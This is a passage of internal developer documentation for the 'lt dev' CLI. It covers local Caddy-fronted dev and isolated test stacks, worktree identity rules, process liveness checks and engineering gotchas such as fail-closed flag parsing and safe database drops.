`processCwd` reads a process's working directory (`/proc/<pid>/cwd`, else `lsof -d cwd`; never on Windows; `undefined` = cannot tell). `processOrigin` reads who owns a process: its group, whether the leader still runs, the leader's parent, command and cwd (`/proc/<pid>/stat`, else `ps -o pgid=,ppid=`). A test that needs a REAL leftover (starter exited) names it to the signal guard with `trustIndirectChild` (`__tests__/support/orphaned-group.ts`), since the guard only trusts direct children. |
| Test session (isolated parallel stack) | `src/lib/dev-test-session.ts` (+ `dev-identity.ts#buildTestIdentity`, `dev-state.ts#TEST_SESSION_FILE`) | `bringUpTestSession` boots a SECOND stack (own URLs `<slug>-test.localhost` / `api.<slug>-test.localhost`, own port band 4500+, own Caddy block `lt-dev:<slug>-test`, own DB `<…>-test`, own session file `state.test.json`, own env bridge `.env.test`, own log files `{api,app}.test.log`, own Nuxt build dir `.nuxt-test` + Nitro output dir `.output-test` via `buildTestAppEnv` — DEV-2715/DEV-2724, both project-forwarded and NOT framework-native, with `testAppEntryCandidates()` looking in the isolated dir FIRST and falling back to `.output/`; `.gitignore` is healed with `.nuxt-*`/`.output-*` and the suffixed dirs are removed on teardown) PARALLEL to the dev session — Playwright never touches developer data, and the dev stack keeps running while tests run. API is run **compiled** (`node dist/src/main.js`) for ts-node stability across long suites, **migrated first** (`startTestApi` → `applyPendingMigrations` with the API's own env, abort on failure — the test DB outlives every run, DEV-3289), then **seeded** when the API has a `seed:test` script (`applyTestSeed`, same env, abort on failure; opt-in by that name, never a plain `seed`, Kai's decision 2026-11-30, DEV-4429); falls back to `pnpm start` (which migrates itself; with `seed:test` the CLI migrates and seeds first). `tearDownTestSession` is idempotent + residue-free (registry entry, session file, env bridge, Caddy block all dropped). The session file names the API from its start on, so a run that ends during the App build still stops it; a test port that a process still holds is freed inside the registry lock only when that process's working directory lies in the project, not in a checkout nested in it (`nestedCheckout`: a `.git` entry below the root, e.g. a Claude Code worktree under `.claude/worktrees/`, which shares the project's test slug), AND it is orphaned: its process group's leader has exited, or was adopted by init (pid 1 only: a Linux subreaper such as `systemd --user` also adopts an IDE started with `code .` in the project, so a leftover adopted there is refused) and runs in the project as well (`processOrigin` → `planTestPortClaim`). The cwd alone is not enough: a server started by hand in the project (terminal, editor, an agent's shell) or a live `lt dev test` stack whose registry entry went missing runs there too, but its starter still runs; and a debug session a Dock-launched IDE spawns sits in the IDE's group, which init adopted at birth, but the IDE itself runs outside the project. Anything else refuses the run, on Windows always (DEV-3153). `lt dev down` also tears down any lingering test stack. The `-test` suffix on the DB matches the TestHelper guard pattern `(-local|-ci|-e2e|-test)$`. Sharded runs (`runShardedTestSession` → `buildShardPlaywrightInvocation`) deliberately pass NO `--reporter` so a project's release-gate reporters (e.g. a no-skips gate) survive under `--shard` (DEV-2676); the HTML reporter is isolated per shard via `shardReportDir()` + `PLAYWRIGHT_HTML_OUTPUT_DIR`/`PLAYWRIGHT_HTML_OPEN=never`. |
| Workspace/standalone detection | `src/lib/dev-project.ts` | Reuses `workspace-integration.ts` helpers; never duplicates detection logic. Also exports `apiNeedsPortPatch`/`appNeedsPortPatch`/`deriveDbName`/`deriveTestDbName` (test-DB name is `<…>-test`, distinct from `<…>-local` and the API unit-test DB). |
| Idempotent legacy port patches | `src/lib/dev-patches.ts` | Patches `config.env.ts` (port 3000), `nuxt.config.ts` (port 3001 + vite proxy target), `playwright.config.ts` (`baseURL`/`host`/`url` + the marker-bracketed `lt-dev:bridge vN` block), and the URL block in every `CLAUDE.md` and `AGENTS.md` (`agentDocFiles`: ng-base-starter keeps the two byte-identical and tests it; a symlinked file, or one whose real path leaves the project root, is skipped, so a committed `projects/app -> ~/.codex` link cannot route the block into global agent instructions; `healVendorClaudeMd` uses the same list). The block is the same on every system: `lt dev up` is the way, `pnpm run start` (API :3000, App :3001, `dev-fallback.ts`) the fallback when it fails; a failing `lt dev up` and the final hint of `lt fullstack init` print the same fallback. CLI 1.57.1 wrote a WSL variant (marker `<!-- lt-dev:wsl -->`); the regenerated block replaces it. All return a no-op `PatchResult` for missing files. The bridge block is re-injected on a **version** bump (`BRIDGE_VERSION`) or a **semantic** code change — never for the consumer formatter's restyling, which owns that file. `canonicaliseBridgeSpan` exports that comparison for `dev-ticket.ts`. |
| Detached-spawn binary override | `src/commands/dev/up.ts` | `process.env.LT_PNPM_BIN` overrides the hardcoded `pnpm` binary (corporate / pinned setups, or bun-based projects via wrapper script). |
| Compiled API launch (opt-in) | `src/lib/dev-api-launch.ts` | `--api-compiled` on `lt dev up` runs the API compiled (`node dist/src/main.js`) instead of ts-node, for stability under browser load (DEV-2525) — same reason `lt dev test` runs compiled. `startCompiledApi` = build → `migrate:up` via `applyPendingMigrations`, the step `lt dev test` shares, with `NODE_ENV=local` like the server (parity with the default `migrate:up && start:local`, whose `start` sets it for both since nest-server-starter 12.7.0; a failed migration ABORTS the start rather than booting a half-migrated DB) → `spawnDetached('node', [entry], { NODE_ENV: 'local' })`; auto-falls-back to the ts-node `start` on build failure / missing dist entry. `findCompiledEntry` (the compiled-entry allowlist `dist/src/main.js` → `dist/main.js`) is single-sourced here and reused by `dev-test-session.ts`. Flag parsed by `isApiCompiledRequested` (honours `--api-compiled` and `--api-compiled=true`, per the yargs-parser gotcha). Only (re)starts a component that is NOT healthy — a running API is kept (`lt dev down` first to switch it). |
| Project-local state | `<project>/.lt-dev/{state.json,api.log,app.log,.env}` | Auto-added to `.gitignore` by `lt dev init`. State JSON is schema-validated on load. The `.env` file is the **ENV bridge** (see below). |
| ENV bridge for external tools | `src/lib/dev-env-bridge.ts` | `lt dev up` writes `<root>/.lt-dev/.env`; `lt dev test` writes `<root>/.lt-dev/.env.test` (same shape, test URLs + `LT_DEV_DB_NAME=<…>-test`) so test runners pick up the isolated stack without disturbing the dev `.env`. Both contain all URLs + `NODE_EXTRA_CA_CERTS`. External test runners (Playwright, IDE extensions, custom scripts) load these files via the auto-injected bridge block in `playwright.config.ts` (see `dev-patches.ts#patchPlaywrightConfig`). `lt dev down` + test teardown remove their respective files. |
| One-shot isolated test wrapper | `src/commands/dev/test.ts` | `lt dev test` (App mode, default) brings up an isolated parallel stack via `dev-test-session.ts`, runs `pnpm run test:e2e` with `.env.test` loaded (runner env from `buildTestRunnerEnv`: the test build dirs too, as the sharded runner gets them via `ctx.appEnv`; without them ng-base-starter's built-server spec looked in `.output/` and skipped; `__tests__/dev-test-runner-env-wiring.test.ts` pins the call from the AST, since the helper's own tests stayed green with the old inline env), then tears the stack down. `--keep` leaves the stack up for debugging (stop later with `lt dev test down`). `--debug` sets `PWDEBUG=1` + `HEADED=1`. `--api` skips the stack and runs `pnpm run test:e2e` in `projects/api` (already DB-isolated). Forwards args after `--`. Signal-safe: SIGINT/SIGTERM trigger teardown before exit. A run in which no test passed fails, also on exit 0 (every test skipped): `judgeTestRun` (`src/lib/dev-test-outcome.ts`) reads the counts of a reporter appended through `PW_TEST_REPORTER` (ADR-047, Gotcha "A CLI `--reporter` REPLACES …"); the same AST guard pins that both App runners use it. |

**Lifecycle:**
1. **`lt dev install [--skip-init]`** — one-time per machine. Verifies Caddy is on PATH (suggests `brew install caddy` / `winget install CaddyServer.Caddy`), creates `~/.lenneTech/Caddyfile` stub, refuses when a Caddy lt dev did not start holds :2019, writes + bootstraps the dedicated LaunchAgent / systemd-user unit, waits up to 8s for port 2019, validates the Caddyfile. Surfaces `sudo -E HOME="$HOME" caddy trust` for the CA install. On Windows it starts Caddy in the background instead of installing a service (`lt dev up` starts it again after a reboot) and points at `caddy trust`. **Auto-chains:** when run inside an lt-dev-capable project that isn't initialized yet, runs `lt dev init` afterwards (`--skip-init` opts out).
2. **`lt dev uninstall [--purge] [--noConfirm]`** — symmetric counterpart. Boots out the LaunchAgent / systemd unit, removes the unit file, optionally purges the Caddyfile + caddy logs. On Windows it stops lt dev's own Caddy (`caddy stop`), never a foreign one.
3. **`lt dev init [--skip-install]`** (alias `migrate`, `m`) — once per project. Idempotent ENV-aware patches + CLAUDE.md URL block + registry entry + `.gitignore`. **Auto-chains:** when the machine isn't prepared yet, runs `lt dev install` first (`--skip-install` opts out).

**Mutual install↔init auto-chaining (no infinite regress):** the two commands prepare each other's precondition, but the chain is **one hop deep and structurally non-recursive** because each command calls the *helper* of the other (`runInstall` / `runMigrate` in `dev-install-helper.ts` / `dev-migrate-helper.ts`), never the other command. Pure predicates in `src/lib/dev-bootstrap.ts` (`isMachinePrepared`, `isProjectInitialized`, `isLtDevProject`) gate the decision and make re-runs no-ops. `runInstall` never calls `process.exit` (the command decides the exit code).
4. **`lt dev up`** — registers Caddy block, allocates internal ports (start 4000), spawns API+App detached. **Self-healing prerequisites:** it no longer just *warns* about legacy hardcoded ports — it runs the same `autoPatch` as `lt dev init` over `config.env.ts`/`nuxt.config.ts`/`playwright.config.ts` so an unmigrated project becomes env-aware (honours the injected `PORT`/URLs) in one command; idempotent (no-op on already-env-aware configs). `autoPatch` only ever touches those configs — never CLAUDE.md — so it is safe in a ticket worktree (ticket URLs reach Claude via the lt-dev plugin hook + `.lt-dev/ticket` marker, not the committed CLAUDE.md; the base project still gets its CLAUDE.md URL block). **Health-aware & idempotent:** re-running probes the actual ports (not just the recorded supervisor PID) and only (re)starts components that are NOT truly serving — a CRASHED one (supervisor/nodemon alive but ts-node dead → port free) or a DEAD one — while leaving a healthy component running untouched (its PID is preserved). Before respawning it terminates the crashed supervisor's whole group (so the idle nodemon doesn't leak and stack) and reclaims any orphaned listener squatting the reused port. All-healthy → no-op (exit 0, "already running"). **"Started" means listening** (DEV-4130): after the spawn, `dev-startup.ts#waitForStartup` waits until every fresh component binds its port, by the same `classifyComponentHealth` + `STARTUP_GRACE_MS` rule as `lt dev status`; a dead pid, or no port after the grace window, exits 1 with the log tail. The former 3 s `findEarlyExits` window passed an API that died later, in `migrate:up`, and Caddy answered 502. By default ts-node is kept (NOT `node dist`) so edits hot-reload immediately; the explicit opt-in `--api-compiled` (parsed via `isApiCompiledRequested`, launched by `startCompiledApi` in `dev-api-launch.ts`) deliberately runs the API compiled for stability under browser load (DEV-2525), knowingly trading hot reload.
5. **`lt dev down`** — SIGTERM the process group, removes Caddy block. A group whose recorded pid already exited is stopped too, while all its members run inside the project (DEV-3153). A recorded pid whose process started at another time than recorded is left running and named.
6. **`lt dev status [--all]`** — current project or all registered. **Honest liveness:** a component is "running" only when its supervisor PID is alive AND its internal port is actually bound; supervisor-alive-but-port-free reads as `starting` while within the 60s startup grace window (booting — a cyan `◐`, never listed as "down") and as `crashed` once it elapses (not the old misleading "running"), and a mixed up/down project shows `degraded` in `--all`. Both point at `lt dev up` to restart just the down half (a `starting` component is left booting, not restarted).
7. **`lt dev doctor`** — Caddy + CA + DNS + port diagnostics (checks our LaunchAgent, **not** `brew services caddy`).
8. **`lt dev test [--api] [--keep] [--debug] [-- args]`** / **`lt dev test down`** — App mode (default) brings up an ISOLATED parallel stack (`<slug>-test.localhost` / `api.<slug>-test.localhost`, DB `<…>-test`), runs Playwright against it, then tears it down. The dev `lt dev up` session is never touched. `--keep` leaves the test stack up for debugging; `lt dev test down` tears a leftover stack down. `--api` runs the API E2E suite in the api project instead (already DB-isolated, no stack needed). Forwards args after `--` to the test runner.
9. **`lt dev tunnel [--api]`** — Cloudflare Quick Tunnel: foreground `cloudflared tunnel --url https://<slug>.localhost --http-host-header <slug>.localhost --no-tls-verify`, prints the public `*.trycloudflare.com` URL. The host-header rewrite is mandatory — without it Caddy's vhost match fails for the random tunnel URL. Tunnels only expose ONE subdomain at a time; start a second `lt dev tunnel --api` in another shell for full external usage.

**Cross-wiring protection:** API gets `APP_URL` so Better-Auth `trustedOrigins` only includes its own App; App gets `BASE_URL` so it only talks to its own API; browser storage is per origin, and every stack has its own (an Angular app additionally gets `NG_PUBLIC_STORAGE_PREFIX=<slug>`, which ng-base's `LtStorageService` reads; a Nuxt app gets no prefix, nothing there reads one); Mongo URI is namespaced via `NSC__MONGOOSE__URI=mongodb://127.0.0.1/<dbName>`; a project on PostgreSQL / MySQL / MariaDB gets its own SQL database per stack via `NSC__DATABASE__URL` / `NSC__DATABASE__OWNER_URL` (API only, created on the local server when missing; the base dev stack keeps the configured one); h3 session cookies are namespaced via `NUXT_SESSION_PASSWORD`, keyed per slug so a cookie sealed by one stack cannot be unsealed by another (dev, `-test` and every `-test-N` shard stack differ). The isolated `lt dev test` stack reuses the same protections under a `-test` suffix (slug `<…>-test`, own origin, DB `<…>-test`, port band 4500+) so it can run literally side-by-side with the dev session.

### Vendor Modification Policy (for CLI-generated content)

The vendored core (`projects/api/src/core/` or `projects/app/app/core/`)
exists as a **comprehension aid** for Claude Code, not as a fork. Any
code the CLI generates or scaffolds into a user project must respect
this separation:

- **Never** generate project-specific code (modules, objects, tests)
  into `src/core/` or `app/core/`. Those trees mirror upstream and
  should only change for generally-useful reasons (bugfixes, security
  fixes, broad enhancements) — which flow back upstream via
  `/lt-dev:backend:contribute-nest-server-core` or
  `/lt-dev:frontend:contribute-nuxt-extensions-core`.
- Generators (`server module`, `server object`, `server test`,
  `server add-property`) always emit into project code outside of
  `src/core/` and import from the framework (specifier resolved via
  `getFrameworkImportSpecifier`).
- When adding new commands that touch vendored trees, keep the mental
  model: **project code extends, inherits from, or overrides core —
  it never patches core in place for project-specific needs.**

**When adding a new `lt server` subcommand:** read existing generators
(`module.ts`, `object.ts`, `test.ts`) first — they already do the
mode detection + import-specifier computation correctly. Copy the
`importFor = (target: string) => getFrameworkImportSpecifier(path, target)`
pattern and inject `frameworkImport` into every `template.generate`
props block.

**Regression safety:** before releasing a new CLI version, run
`npm run test:vendor-init` to verify all 4 init scenarios still pass.
The script creates fresh projects in `/tmp/lt-it/*`, runs the full
init → generate → tsc → build → migrate:list pipeline, and asserts
~120 invariants. Runs in ~15-20 minutes on a decent machine. Also run
`npm run test:frontend-vendor-init` to cover the frontend-vendor and
fullstack-both-vendor paths.

---

## Gotchas & Learnings

### TypeScript Strict Mode
Unused variables cause build failures. Only destructure what you use:
```typescript
// BAD: const { config, filesystem } = toolbox;
// GOOD: const { filesystem } = toolbox;
```

### ESLint Perfectionist Rules
Functions and types must be alphabetically sorted. Build fails otherwise.

### Alias Conflicts
Conflicts only occur at the **same hierarchical level**:
```
OK - different parents:
  cli/rename.ts    ['r']  → lt cli r
  npm/reinit.ts    ['r']  → lt npm r

CONFLICT - same level:
  cli/cli.ts       ['c']  → lt c
  claude/claude.ts ['c']  → lt c
```
**Rule**: Only change aliases if conflict at same level.

### Config File Priority
`lt.config.json` > `lt.config.yaml` > `lt.config`

### Test Warnings
Use `suppressWarnings: true` when creating Config instances in tests.

### Manual (service/OS-dependent) tests: `*.manual.ts` <!-- Added: 2026-05-24 -->
`npm test` must report **zero skipped tests**. Tests that need a real
external service or OS integration (a live Qdrant/MongoDB, real
`launchctl` + `caddy`, etc.) must NOT use `test.skip` inside a normal
`*.test.ts` — a conditional skip still shows up as "skipped" and can be
unsafe (e.g. `dev-service-e2e` would `launchctl bootout` the user's live
`lt dev` daemon via the shared label). Instead:
- Name the file `*.manual.ts`. `include` in `vitest.config.mts`
  (`__tests__/*.test.ts`) only matches top-level `*.test.ts`, so
  `*.manual.ts` is **excluded, not skipped**. (That pattern is also why a
  stray `__tests__/temp-*/…/*.test.ts` left by an aborted run is never collected.)
- Run them on demand: `npm run test:manual` (all `*.manual.ts`,
  `vitest.manual.config.mts`) or a specific script like `npm run test:e2e:service`.
- Keep an in-file guard (platform/service/real-daemon checks) so the
  manual run self-skips safely instead of damaging a live setup.

### gluegun `patching.update` parses `.json` files <!-- Added: 2026-05-24 -->
`patching.update(path, cb)` hands `cb` a **parsed object** for any path
ending in `.json`, and a **string** otherwise (see
`node_modules/gluegun/build/toolbox/patching-tools.js#readFile`). A
String-based callback on a `.json` file (`(c: string) => c.replace(...)`)
throws `c.replace is not a function` at runtime — and TypeScript does NOT
catch it (the gluegun signature is `any`). For `.json`, mutate the object
(`(cfg) => { cfg.x = y; return cfg; }`) or, for a reusable rename, use
`src/lib/package-name.ts#setPackageName` (reads/writes via `filesystem`,
fully unit-tested).

### `lt dev` liveness: supervisor PID alive ≠ component serving <!-- Added: 2026-06-08 -->
`lt dev up` spawns each component as a detached `pnpm start` / `pnpm dev` and
records THAT wrapper's PID in `state.json`. But the wrapper is the top of a chain
(`pnpm start` → `sh -c "migrate:up && start:local"` → `pnpm` → `nodemon` →
`ts-node src/main.ts`). When the inner ts-node crashes (a known ts-node-under-load
instability — e.g. during `pnpm run check`), **nodemon survives** ("waiting for
file changes"), so the recorded wrapper PID stays alive while NOTHING listens on
the internal port. Any liveness check based on `isPidAlive(pids.api)` alone is
therefore a lie ("api: running" while `curl :PORT` → connection refused).
**Rule:** treat a component as `running` only when the supervisor PID is alive AND
its internal port is bound — use
`classifyComponentHealth({ pid, portBound, startedAt })` (`src/lib/dev-state.ts`)
with a `listenSnapshot([...ports])` (`src/lib/dev-process.ts`) probe. The classifier
is a **4-state** model:
- `running` — wrapper PID alive AND port bound.
- `starting` — wrapper PID alive, port NOT bound yet, but within `STARTUP_GRACE_MS`
  (60s) of `startedAt`. The slow API boot (swc compile + Mongo + Better Auth +
  migrations) can take 15-30s+ to bind its port; during that window "port free"
  means BOOTING, not crashed — reporting it as `crashed` was a false-positive that
  made users restart a healthy, still-booting stack. Passing `startedAt` is what
  unlocks this state; without it a booting component still reads as `crashed`
  (backward compatible). Guarded against clock skew / unparseable timestamps
  (`Number.isFinite(ageMs) && ageMs >= 0`).
- `crashed` — wrapper PID alive, port free, AND the grace window has elapsed.
- `dead` — no live wrapper PID.

Consumed by `lt dev status` (honest labels + a cyan `starting` glyph; the pure
`summarizeStackHealth` / `partitionComponentStates` helpers drive the `--all` glyph
and the down-half hint, and a `starting` component is NEVER listed as "down") and
`lt dev up` (selective restart: a `running` OR still-booting `starting` component is
KEPT — re-running `up` during a boot must NOT kill+restart the still-booting
component; only `crashed`/`dead` are (re)started, terminating the crashed
supervisor's group first via `terminateProcessGroup` so the idle nodemon doesn't
leak/stack). `up` resets the session `startedAt` only when something was actually
(re)started, so a freshly restarted component's grace window is measured from its
real start, not an inherited stale time. The *automatic* crash-heal must never
silently switch to compiled `node dist` to "stabilise" — that breaks hot-reload;
restart-on-crash (`lt dev up`) is the intended remedy. The user-driven
`--api-compiled` opt-in is the sanctioned exception: it trades hot reload
*knowingly*, on explicit request (see `dev-api-launch.ts#startCompiledApi`).

### `spawnDetached` raises the FD limit via an exec-in-place `sh` wrapper <!-- Added: 2026-07-20 -->
`spawnDetached` (`src/lib/dev-process.ts`) launches each `lt dev` component as
`spawn('/bin/sh', ['-c', 'ulimit -n 65536 …|| ulimit -n 10240 …|| true; exec "$0" "$@"', cmd, ...args])`
instead of `spawn(cmd, args)` directly. Reason: macOS's default soft `RLIMIT_NOFILE`
is **256** (launchd/system default, inherited by the terminal that runs `lt dev up`
and thus by its detached children — NOT a consequence of the lt-dev LaunchAgent,
which runs only Caddy). The dev file-watcher (nest/nuxt → chokidar) exhausts a
soft-256 limit on a monorepo → intermittent `EMFILE: too many open files, watch`
crashes on boot that forced a manual `lt dev up`.
**Two invariants a future edit must NOT break** (both unit-tested in
`__tests__/dev-process.test.ts`):
- **`exec` stays** — it replaces the shell image IN PLACE, so `child.pid` and the
  detached process group are still the REAL process. PID tracking + the negative-PID
  group-kill in `terminateProcessGroup` / `killProcessGroup` depend on this. (Test:
  the child echoes its own `process.pid`; it must equal the recorded pid.)
- **`"$0" "$@"` stays** — cmd/args arrive as separate, double-quoted positional
  parameters, never interpolated into the `-c` script text, so shell metacharacters
  in a path/arg cannot inject. (Test: args with `;`, `|`, `$(…)`, backticks arrive
  verbatim.)
The ulimit cascade tries a high limit first and falls back on machines with a lower
`kern.maxfilesperproc`; `2>/dev/null … || true` keeps it best-effort so it can never
fail the spawn. `/bin/sh` is hardcoded — fine, the whole `lt dev` module is already
Unix-only (process groups, LaunchAgent/systemd). Side effect: a bogus `cmd` no longer
returns `pid === undefined` (the outer `sh` spawns fine; the inner `exec` exits 127 a
few ms later), but `classifyComponentHealth` reaps that as `dead`/`crashed` on the
next status/up, so callers self-correct.

### `projectSlug` ignores unmodified template names + is worktree-aware <!-- Added: 2026-06-16 -->
`dev-identity.ts#projectSlug` is the single source of truth for the `lt dev` slug
(`<slug>.localhost`, DB name, registry key, `lt ticket` URLs). Older projects
scaffolded before rename-on-init still carry the template's `name: "lt-monorepo"`
in their root `package.json` — so a project living in `imo/` would slug to
`lt-monorepo` and `lt ticket start DEV-2314` would build `lt-monorepo-2314`
instead of `imo-2314`. `lt fullstack init` rewrites the name (`setPackageName`)
and `lt dev init` heals it after the fact (`renameUnmodifiedTemplatePackage`), but
**`lt ticket start` / `lt dev up` never run either** — they read the slug live.
**Rule:** `projectSlug` treats an `isUnmodifiedTemplateName` value (e.g.
`lt-monorepo`) as non-identifying and falls back to the PROJECT DIRECTORY name.
The fallback resolves the basename via the **main git worktree**
(`git rev-parse --git-common-dir` → parent), NOT the current dir: a linked
`lt ticket` worktree `imo-2314/` must inherit base slug `imo` (so
`buildTicketIdentity` yields `imo-2314`), otherwise it would double-suffix to
`imo-2314-2314`. `isUnmodifiedTemplateName` + `UNMODIFIED_TEMPLATE_NAMES` live in
`dev-identity.ts` (re-exported from `package-name.ts` for back-compat) to avoid an
import cycle.

### A worktree without a ticket gets a stack of its own <!-- Added: 2026-12-11 -->
A Claude Code worktree (`.claude/worktrees/<name>`, inside the checkout) or any other linked
`git worktree` used to resolve to the main checkout's identity: same slug, registry entry,
Caddy block and database. `lt dev up` there either aborted (`detectSlugConflict`, main stack
running) or took the main checkout's entry over and wrote into the developer's dev database.
`resolveDevIdentity` now gives it `wt-<folder>` (`deriveWorktreeId`: slugified; longer than 24
characters, or ending in `-test`, `-test-<n>`, `-local` or `-dev` → shortened plus `h` and a
6-digit hash) through the same `buildTicketIdentity` / `deriveTicketDbName` path a ticket uses
(DEV-4564). The endings are hashed because the stack derivations use them: a test stack appends
`-test`, a shard `-test-<n>`, `deriveTestDbName` strips `-local` / `-dev`. Folder `login-test`
plainly named was the test stack of `login`, and `lt dev test` in `login` tore down, migrated
and tested `login-test`'s dev database (found in the 1.62.0 review).
- **Precedence:** `--ticket` > `.lt-dev/ticket` > worktree detection. `lt ticket` worktrees are
  linked worktrees too; the marker keeps them as they were.
- **Nothing is written** to mark such a worktree; `detectLinkedWorktree` asks git on every call
  (`--git-dir` ≠ `--git-common-dir`, GIT_* hook variables stripped). So `lt ticket list` / `stop`
  never treat it as a ticket. A **bare repository**'s worktrees keep the plain identity: there is
  no main checkout, and a suffix would move the developer's everyday checkout onto an empty DB.
- **`wt-` is reserved** for this (`isReservedTicketId`), so `lt ticket start wt-x` cannot collide;
  so is a bare `wt`, whose test stack `<slug>-wt-test` reads like one.
- **Cleanup is record-based.** `lt dev up` / `lt dev test` mark the registry entry
  `worktree: true`, and the test teardown leaves a minimal record when the worktree has none
  (`worktreeRecordAfterTest`; before, a worktree that only ran `lt dev test` lost its only record
  and leaked its test databases). `planWorktreeStackSweep` (run by `lt dev prune` and the
  `lt dev up` auto-prune) drops the databases such an entry's id scopes once its folder is gone
  AND git no longer lists the worktree (`listLiveWorktreeIds`), and only then
  `removeWorktreeStackRecords` deletes the entry and the Caddy block. A missing folder alone is
  no proof: after the main checkout was renamed, or with the worktree on an unmounted volume, the
  recorded path is gone and git still lists it (the first version dropped such a live worktree's
  databases). `planRegistryPrune` skips these entries: deleting the record first would orphan
  its databases for good. Anything uncertain keeps the whole entry (no database or worktree
  listing, a failed or declined drop, a protected name).

### `lt dev up` self-heals legacy ports; teardown auto-discards pristine patches <!-- Added: 2026-06-16 -->
`lt dev` / `lt ticket` commands establish their own prerequisites — the user never
has to run `lt dev init` first. `lt dev up` now runs the same `autoPatch`
(`dev-patches.ts`) as `lt dev init` over `config.env.ts`/`nuxt.config.ts`/
`playwright.config.ts` (was: warn-only). Without it an unmigrated project hardcodes
`port: 3000`/`3001`, ignores the injected `PORT` (`buildDevEnv` sets it per
component), binds the framework defaults and misses Caddy → the (ticket) URLs don't
route and collide with parallel stacks. `autoPatch` never touches CLAUDE.md, so it
is **ticket-safe** (the committed CLAUDE.md must not carry per-ticket URLs; those
reach Claude via the lt-dev plugin hook + `.lt-dev/ticket` marker — see
[up.ts](src/commands/dev/up.ts)). `lt dev test`'s isolated stack
(`dev-test-session.ts#bringUpTestSession`) self-heals the same way — but **before
its `pnpm run build`**, because the test API runs COMPILED (`node dist/...`): an
unpatched `config.env.ts` would bake `port: 3000` into the bundle and miss Caddy.
**Teardown consequence + fix:** in a worktree these are *uncommitted* tracked
patches, which would make `lt ticket stop` refuse (its `worktreeSafetyReport`
dirty-source guard). So `dev-ticket.ts` classifies a dirty config as
**auto-discardable** when it is a *pristine* lt-dev patch — verified precisely by
re-deriving `autoPatch(HEAD blob)` and comparing to the working tree (`git show
HEAD:<path>`); any extra developer edit on top makes them differ → treated as real
work, never discarded. `worktreeDirtyOnlyAutoDiscardable` (generated OR pristine
lt-dev) drives `lt ticket stop`'s auto-force.
**Porcelain trap (fixed here):** the generic `git()` helper `.trim()`s its output,
which eats the leading space of a tracked-modified porcelain line (` M path`) and
shifts `porcelainPath`'s `slice(3)` by one (`projects/…` → `rojects/…`). Old tests
missed it because they only used untracked (`??`, no leading space) files. Always
read porcelain via `gitStatusPorcelain` (no per-line trim), never the trimming
`git()`.

### Angular reads its deploy URLs at runtime now — no environment patching <!-- Added: 2026-07-10, rewritten: 2026-11-06 -->
`lt deployment create` used to rewrite an Angular app's `environment.{prod,develop,test}.ts`
(`src/lib/angular-environments.ts`), because the Angular 14 ng-base-starter baked its API URL
into the bundle: one image per branch could not be promoted, and an unpatched deploy called
`http://127.0.0.1:3000` on the end user's machine. ng-base-starter 22 renders server-side and
reads `NG_*` from the stage env at request time (handed to the browser via `TransferState`),
exactly like a Nuxt app reads `NUXT_*`, so the patcher was removed and the checklist prints the
`NG_*` names. Legacy Angular 14 projects are out of scope of the Angular plan; they keep their
committed environment files, which the CLI no longer touches.

### A flag that PREVENTS destruction must fail closed — `=== true` fails open <!-- Added: 2026-07-14 -->
gluegun parses argv with **`yargs-parser` and declares no booleans**
(`node_modules/gluegun/build/toolbox/parameter-tools.js` → `yargsParse(commandArray)`), so a
flag does NOT arrive as `true` in most spellings people actually type:

| argv | `parameters.options['keep-db']` |
|---|---|
| `--keep-db` | `true` (boolean) |
| `--keep-db=true` / `--keep-db true` | `'true'` (**STRING**) |
| `--keep-db=1` | `1` (**NUMBER**) |
| `--keep-db 2200` | `2200` — **and the positional is GONE** (`parameters.first` is `undefined`) |

The idiom `options.x === true` is therefore only safe for flags that **ENABLE** something
(`--force`, `--dry-run`): a parse quirk means "don't force" → fail-CLOSED → safe. It is
exactly backwards for a flag that **PREVENTS** something. `lt ticket stop --keep-db=true`
evaluated `'true' === true` → `false` → and **dropped the database the user explicitly asked
to keep**. Irreversibly.

**Rules:**
- A guard on a destructive action reads the flag's **presence** as intent; only an explicit
  negation (`--no-x`, `--x=false`) proceeds. See `dev-ticket.ts#keepDbFlag`.
- A value-less flag can swallow the next positional. Surface it (`strayValue`) and recover
  it — never let it silently fall through to a marker/default and act on a *different*
  target than the user named.
- Extract the decision into a **pure predicate** in `src/lib/` and test it against gluegun's
  own `parseParams` (see the contract suite in `__tests__/dev-ticket.test.ts`). A guard
  buried in the gluegun `run()` closure is untestable, and this one was destroying data.
- The rest of the repo already writes `=== true || === 'true'` in 15+ places. Follow it.

### Derived names for destructive targets need a post-condition <!-- Added: 2026-07-14 -->
`lt ticket stop` drops the ticket's databases by default (the env — worktree AND registry
entry — is gone afterwards, so they are orphans nothing references, lists, or reuses; keeping
them was how machines accumulated hundreds of dead DBs). But the name it drops is **derived**,
never observed — and two derivations round-trip onto the *wrong* database:

- **Reserved ids.** `deriveTicketDbName` and `deriveTestDbName` both strip a trailing
  `-(local|dev)` before appending their suffix. So project DB `imo-local` + ticket id `local`
  derives back to **`imo-local`** (the developer's main dev DB) and its test DB to
  **`imo-test`** (the project's E2E DB). Same for ids `dev` and `test`.
- **Slug-keyed global registry.** `~/.lenneTech/projects.json` is keyed by slug alone, so
  `<slug>-<id>` can be a genuinely different project (`imo` + ticket `admin` collides with a
  real sibling project `imo-admin`). Its `dbName` is *that* project's.

**Rule:** never let a derivation aim an irreversible action. Validate the *result* against the
target's expected shape and refuse anything else (`isTicketScopedDb`, `planTicketDbDrop`), and
reject the inputs that create the collision (`isReservedTicketId`, enforced in `ticket start`).
Also: run the **fallible** step before the **irreversible** one — `git worktree remove` can
fail, `dropDatabase` cannot be undone, so the worktree goes first. And keep `dropDatabase`'s
shape: the DB name travels percent-encoded in the URI **path** and `--eval` is a **constant**,
which is what makes an arbitrary name un-injectable — do not batch the drops into a built eval
to save a spawn.

### A patcher that owns a block inside a formatted file must compare it semantically — and version it <!-- Added: 2026-07-22 -->
`patchPlaywrightConfig` (`src/lib/dev-patches.ts`) injects a marker-bracketed
`// >>> lt-dev:bridge vN >>>` block into the CONSUMER project's
`playwright.config.ts` — a file that project's own formatter owns and restyles on
every `format` / pre-commit run. The block used to be compared **byte-for-byte**
against the freshly generated one, so any cosmetic reformatting read as
"outdated", got rewritten, and the formatter flipped it straight back: every
`lt dev up` / `lt dev test` left `playwright.config.ts` permanently dirty in the
working tree. Confirmed in the wild — `document-analyzer` carried a quote-flipped
block and was rewritten on every single lt-dev command.

**This was the SECOND fix for the same class.** 1.32.1 (`69cdabb`) tried to solve
it by making the EMITTED block match one formatter's output (`"utf8"` → `'utf8'`,
expanded braces). That only holds for projects on that exact formatter + config.
Never chase a formatter's style; be indifferent to it.

**The third one (1.50.4) came from a printWidth.** turboops formats with oxfmt at
`printWidth: 80`, and both bridge imports are longer than that (83 and 81
